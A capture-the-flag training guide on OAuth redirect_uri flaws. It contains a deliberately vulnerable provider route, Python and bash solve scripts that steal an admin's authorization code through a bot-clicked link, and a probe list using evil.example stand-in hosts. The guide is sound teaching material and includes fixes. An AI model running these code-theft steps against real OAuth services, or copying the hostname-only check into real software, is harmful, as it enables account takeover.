# OAuth Weaknesses

> **Category:** Web · Advanced · **Difficulty:** Advanced · **Lab demo:** `solves/s37_oauth.py` (verified ✔, provider and client in one lab, real Chrome victim)
> **Related:** [14 CSRF](../../challenge-types/cross-site-request-forgery/README.md) · [24 Auth bypass](../../challenge-types/authentication-bypass/README.md) · [27 JWT](../../challenge-types/jwt-vulnerabilities/README.md)
> **Practice first:** exercise W37 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** OAuth 2.0 lets a user log in to a **client** app ("Shop") through an **authorization server/provider** ("Login with X"). The provider sends an **authorization code** to the client's `redirect_uri`. If `redirect_uri` validation is loose, the code can be sent to the attacker, who redeems it and logs in as the victim.
- **Objective:** Steal a victim's code or token, or link your account to theirs, then act as them on the client.
- **Concepts:** Authorization-code flow, `redirect_uri`, `state` (CSRF protection), PKCE, implicit flow, scopes.
- **Why organisers use it:** It's a multi-party flow where small validation gaps lead to account takeover.
- **Difficulty:** Advanced.

## Recognition
- **Signals:** "Login with …" buttons; URLs like `/authorize?client_id=…&redirect_uri=…&response_type=code&state=…`; callbacks `/callback?code=…&state=…`; `/.well-known/openid-configuration`.
- **Descriptions:** "Single sign-on for all our apps", "Log in with LabID", "The admin is always logged in to LabID".
- **What to test first:** how strictly `redirect_uri` is validated, whether `state` is required, and whether codes are single-use and bound to the client and redirect URI.

```text
victim ──(1) /authorize?redirect_uri=R──▶ provider (victim already logged in)
provider ──(2) 302 R?code=XYZ──▶ victim's browser ──▶ R  (if R is attacker's, attacker gets XYZ)
attacker ──(3) client/callback?code=XYZ──▶ client exchanges XYZ ⇒ session as victim
```

## Prerequisites
- **Essential:**
  - The **authorization code** is a short-lived bearer secret: whoever redeems it first gets the session.
  - `redirect_uri` must match a registered value **exactly**. Common loose checks: prefix match, host-only match, regex mistakes, allowing subpaths (combine with an open redirect), allowing any port.
  - `state` must be random and checked on callback. Without it, login CSRF (attaching the attacker's account) is possible.
- **Helpful:** PKCE (`code_challenge`/`code_verifier`) binds a code to the client instance that started the flow, which stops stolen codes in public clients. The implicit flow (`response_type=token`) puts tokens in the URL fragment (leaks via Referer and history).
- **Advanced:** Scope upgrade at the token endpoint; `response_mode=web_message`/`form_post` tricks; OpenID Connect `id_token` validation flaws (alg none, audience not checked); SSRF via dynamic client registration (`logo_uri`, `jwks_uri`).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp | Capture every step of the flow; edit `redirect_uri` | turn off auto-follow to see each 302 |
| Python requests (`allow_redirects=False`) | Probe validation with your own provider account | see solve |
| Receiver (attacker host) | Collect leaked codes | must be accepted by the validation |
| Hosted page | Deliver the malicious authorize link to the bot | or send the link directly if the bot visits links |

### Scripts and automation
- **redirect_uri probe matrix** (run with your own provider session cookie):
  ```python
  CANDS = ["https://evil.example/cb", f"{REG}/../x", f"{REG}x", f"{REG}?next=https://evil.example",
           REG.replace("://", "://evil.example@"), REG + "#@evil.example", REG.replace(":5000", ":5001")]
  for u in CANDS:
      r = s.get(AUTH, params={"client_id": CID, "redirect_uri": u, "response_type": "code"}, allow_redirects=False)
      print(r.status_code, u, "->", r.headers.get("Location", "")[:80])
  ```

## Solving workflow
1. **Walk the normal flow** with your own account and record every request: authorize URL parameters, callback, token exchange.
2. **Probe `redirect_uri` validation** with your own provider session (`allow_redirects=False`): different host, same host with a different path, a different port, a subdomain, `@`/`#` tricks, an open redirect on the client. Note which ones yield a 302 with a code.
3. **Check `state`:** remove or reuse it. Is the callback still accepted?
4. **Check code binding:** redeem your own code twice; redeem it with a different `redirect_uri`.
5. **Build the attack** from the loosest accepted variant: a malicious authorize link → the victim's code lands on your receiver.
6. **Redeem the stolen code** at the legitimate client callback, then access the victim's resources.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Shop uses LabID single sign-on. The admin is always logged in to LabID and clicks links in support tickets. Your own LabID account is `player`."* Provider: `/oauth/provider/authorize`; client callback: `/oauth/client/callback`.

**Vulnerable code** (provider compares only the hostname; client doesn't check `state`):
<!-- BEGIN lab-source routes/advanced.py:oauth_authorize -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.get("/oauth/provider/authorize")
def oauth_authorize():
    # The provider recognises the logged-in user by its own cookie.
    # Players get their own low-privilege provider account via the provider_user cookie.
    user = "admin" if request.cookies.get("lab_admin") == "1" else request.cookies.get("provider_user")
    if not user:
        return "login to provider first", 401
    redirect_uri = request.args.get("redirect_uri", REGISTERED_REDIRECT)
    if urlparse(redirect_uri).hostname != urlparse(REGISTERED_REDIRECT).hostname:
        return "redirect_uri not allowed", 400              # host-only check: the bug
    code = secrets.token_urlsafe(12)
    CODES[code] = user
    sep = "&" if "?" in redirect_uri else "?"
    return redirect(redirect_uri + sep + urlencode({"code": code, "state": request.args.get("state", "")}))
```
<!-- END lab-source routes/advanced.py:oauth_authorize -->

**Solve script:**
<!-- BEGIN demo-code s37 -->
_File: `challenges/web/scripts/lab/solves/s37_oauth.py`_

```python
"""37 OAuth: the provider only checks the redirect_uri HOSTNAME, so a URI on the same host
but a different port (our server) receives the victim's authorization code."""
from urllib.parse import urlencode
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
AUTH = f"{BASE}/oauth/provider/authorize"

step("Probe redirect_uri validation with OUR OWN provider account (player)")
me = {"provider_user": "player"}
for uri in ["http://evil.example/cb", "http://localhost:5000/other", f"{ATTACKER}/collect"]:
    r = requests.get(AUTH, params={"client_id": "shop", "redirect_uri": uri},
                     cookies=me, allow_redirects=False)
    print(f"    {uri:32} -> {r.status_code} {r.headers.get('Location', r.text)[:70]}")
step("Hostname 'localhost' is all that's checked: port and path are free -> our server is allowed")
link = AUTH + "?" + urlencode({"client_id": "shop", "redirect_uri": f"{ATTACKER}/collect", "state": "x"})
show("malicious link", link)
show("bot", admin_bot("37", link))
hit = wait_for_log(lambda e: "code" in e["args"])
show("leaked", hit)
code = hit["args"]["code"]

step("Redeem the stolen code at the legitimate client callback")
s = requests.Session()
show("callback", s.get(f"{BASE}/oauth/client/callback", params={"code": code}).text)
r = s.get(f"{BASE}/oauth/client/me")
show("me", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s37 -->

**Actual output:**
<!-- BEGIN demo-output s37 -->
```text
$ python3 solves/s37_oauth.py
[*] Probe redirect_uri validation with OUR OWN provider account (player)
    http://evil.example/cb           -> 400 redirect_uri not allowed
    http://localhost:5000/other      -> 302 http://localhost:5000/other?code=P6ookhMET3nRkTuu&state=
    http://localhost:5001/collect    -> 302 http://localhost:5001/collect?code=q6hsfNo8QOVvMJfi&state=
[*] Hostname 'localhost' is all that's checked: port and path are free -> our server is allowed
    malicious link: http://localhost:5000/oauth/provider/authorize?client_id=shop&redirect_uri=http%3A%2F%2Flocalhost%3A5001%2Fcollect&state=x
    bot: {'bot': 'visited'}
    leaked: {'args': {'code': '-ZsovHqStKKOtoyl', 'state': 'x'}, 'body': '', 'path': '/collect?code=-ZsovHqStKKOtoyl&state=x'}
[*] Redeem the stolen code at the legitimate client callback
    callback: logged in to client as admin
    me: {'billing_token': 'FLAG{redirect_uri_host_check_only}', 'user': 'admin'}
[+] FLAG: FLAG{redirect_uri_host_check_only}
```
<!-- END demo-output s37 -->

**Interpretation:** Probing with our own account: a foreign host is rejected (400), but `localhost:5000/other` and `localhost:5001/collect` (a different **port and path** on the same hostname) both get a code, so validation is hostname-only. We sent the admin bot an authorize link with `redirect_uri=http://localhost:5001/collect`; the provider (seeing the admin's session) redirected the bot there with the admin's code. Redeeming that code at the real client callback logged us in **as admin**, and `/oauth/client/me` returned the billing token.

**Why it works:** The provider treated "same host" as "same client". In real deployments, the equivalent is any attacker-influenced URL on the allowed domain: user pages, an open redirect, a different port or app on the same host. Fixes: exact-match `redirect_uri` against the registered list, require PKCE, check `state`, and bind codes to client and redirect URI at the token exchange.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s37 -->
_File: `challenges/web/scripts/lab/solves/s37_oauth.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 37 OAuth redirect_uri from a Kali terminal: test redirect_uri values with curl (no redirects followed),
# send the victim a link that redirects their code to us, redeem it at the real callback.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; AUTH=$T/oauth/provider/authorize
curl -s -X POST $A/reset >/dev/null
for uri in http://evil.example/cb http://localhost:5000/other $A/collect; do
  printf '%-30s -> %s\n' "$uri" "$(curl -s -o /dev/null -w '%{http_code} %{redirect_url}' -b provider_user=player -G $AUTH --data-urlencode client_id=shop --data-urlencode "redirect_uri=$uri")"
done
link="$AUTH?client_id=shop&redirect_uri=$(jq -rn --arg u "$A/collect" '$u|@uri')&state=x"
curl -s -G $T/bot/visit --data-urlencode demo=37 --data-urlencode "url=$link" | jq -c .
sleep 1; code=$(curl -s $A/log | jq -r '.[] | .args.code // empty' | head -1); echo "[*] leaked code: $code"
J=/tmp/wk/w37.jar; rm -f $J
curl -s -c $J -b $J -G $T/oauth/client/callback --data-urlencode "code=$code" | head -c 120; echo
curl -s -b $J $T/oauth/client/me | tee /tmp/wk/w37; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w37 | head -1)"
```
<!-- END demo-kali s37 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s37 -->
```text
$ bash solves/s37_oauth.sh
http://evil.example/cb         -> 400 
http://localhost:5000/other    -> 302 http://localhost:5000/other?code=Fl1-aSnKNke3aqac&state=
http://localhost:5001/collect  -> 302 http://localhost:5001/collect?code=l-J3DqVqCHry8De3&state=
{"bot":"visited"}
[*] leaked code: VzXpAmJQov5Aidv9
logged in to client as admin
{"billing_token":"FLAG{redirect_uri_host_check_only}","user":"admin"}

[+] FLAG: FLAG{redirect_uri_host_check_only}
```
<!-- END demo-kali-output s37 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Following redirects automatically:** you never see which URI the provider accepted. Use `allow_redirects=False`.
- **Probing with no provider session:** you only see "login first". Use your own account.
- **Redeeming at the token endpoint without client credentials:** go through the client's callback instead, which redeems the code for you.
- **Codes expire quickly / single-use:** redeem immediately, and don't let the victim's browser reach the real callback first.
- **Dead end:** exact-match `redirect_uri` + PKCE + `state`. Look for open redirects on the registered URI's host, or token-validation bugs.

### Advanced techniques and variations
- **Open redirect chaining:** `redirect_uri=https://client.com/logout?next=https://evil` when subpaths are allowed.
- **Implicit flow token theft** via Referer leakage from the callback page to third-party resources.
- **Login CSRF / account linking:** no `state` → link the victim's client account to *your* provider identity, then log in as them later.
- **`id_token` forgery:** OIDC clients that don't verify signatures or `aud` ([27](../../challenge-types/jwt-vulnerabilities/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | "Login with …", `/authorize?…redirect_uri=…`, `/callback?code=` |
| **First 3 actions** | record full flow · probe redirect_uri variants with own account (no auto-redirect) · test state/code reuse |
| **Tools** | Burp, requests `allow_redirects=False`, receiver |
| **Key ideas** | host-only/prefix matching · port/path changes · open-redirect chaining · missing state |
| **Next steps** | redeem stolen code at the client callback → victim session |
| **Pitfalls** | auto-redirects, no own provider session, code expiry |
